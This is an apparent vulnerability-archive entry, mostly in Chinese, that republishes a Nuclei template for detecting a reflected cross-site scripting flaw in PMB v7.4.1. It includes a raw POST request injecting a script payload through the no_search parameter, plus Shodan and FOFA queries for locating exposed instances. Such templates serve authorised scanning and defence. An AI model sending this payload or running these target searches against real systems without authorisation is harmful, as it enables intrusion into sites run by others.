---
title: 'pmb-xss: PMB v7.4.1 - Cross Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: sigb
product: PMB v7.4.1
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-xss.yaml
biupoc_url: https://poc.biu.life/ti/Q0PbIFjziul5l1mHUXxaEYsDkkAbZV77WvGYi2N60c4fJdD3mJMTqyIC-IZo-0HP6Twz9eVzpCqpC2uarewflV8N
references:
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/AetherBlack/CVE/blob/main/PMB/readme.md
- https://keyzen.net/posts/article/2023/cve-pmb/
- https://pentest-tools.com/vulnerabilities-exploits/pmb-746-cross-site-scripting_2188
- https://scanrepeat.com/vulnerability-database/pmb-cross-site-scripting
---

# pmb-xss: PMB v7.4.1 - Cross Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Q0PbIFjziul5l1mHUXxaEYsDkkAbZV77WvGYi2N60c4fJdD3mJMTqyIC-IZo-0HP6Twz9eVzpCqpC2uarewflV8N) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：PMB v7.4.1
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

PMB v7.4.1 allow attacker to inject arbitrary malicious HTML or Javascripts code in user web browser via no_search parameter

## PoC

```yaml
id: pmb-xss

info:
  name: PMB v7.4.1 - Cross Site Scripting
  author: r3Y3r53
  severity: medium
  description: |
    PMB v7.4.1 allow attacker to inject arbitrary malicious HTML or Javascripts code in user web browser via no_search parameter
  reference:
    - https://github.com/jenaye/PMB
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
    shodan-query:
      - http.favicon.hash:1469328760
      - http.html:"pmb group"
    product: pmb
    vendor: sigb
    fofa-query:
      - icon_hash=1469328760
      - body="pmb group"
  tags: xss,pmb,cms,vuln

http:
  - raw:
      - |
        POST /pmb/opac_css/index.php?lvl=search_result&search_type_asked=extended_search HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        add_field=&search%5B%5D=f_1&op_0_f_1=EXACT&field_0_f_1%5B%5D=gang&explicit_search=1&search_xml_file=search_fields&delete_field=&launch_search=1&page=&no_search=0&ij6fm%22%3e%3cscript%3ealert(1337)%3c%2fscript%3evg9q6c4g1mk=1

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '<script>alert(1337)</script>'

      - type: word
        part: body
        words:
          - 'PMB Group'
          - 'pmbDojo'
        condition: or

      - type: word
        part: header
        words:
          - "text/html"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100db372c6ad18e813581501bc4b66fea1eb41f0fd8431b0be08ebb6c7ce953839f022100d9cebbb183508c93350a596e9a1ae3b8e31109889dbc22ba7b4d789932684b8a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_pmb-xss-pmb-v7-4-1-cross-site-scripting.yaml`](../../pocs/2025/2025_pmb-xss-pmb-v7-4-1-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/pmb-xss.yaml
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/AetherBlack/CVE/blob/main/PMB/readme.md
- https://keyzen.net/posts/article/2023/cve-pmb/
- https://pentest-tools.com/vulnerabilities-exploits/pmb-746-cross-site-scripting_2188
- https://scanrepeat.com/vulnerability-database/pmb-cross-site-scripting
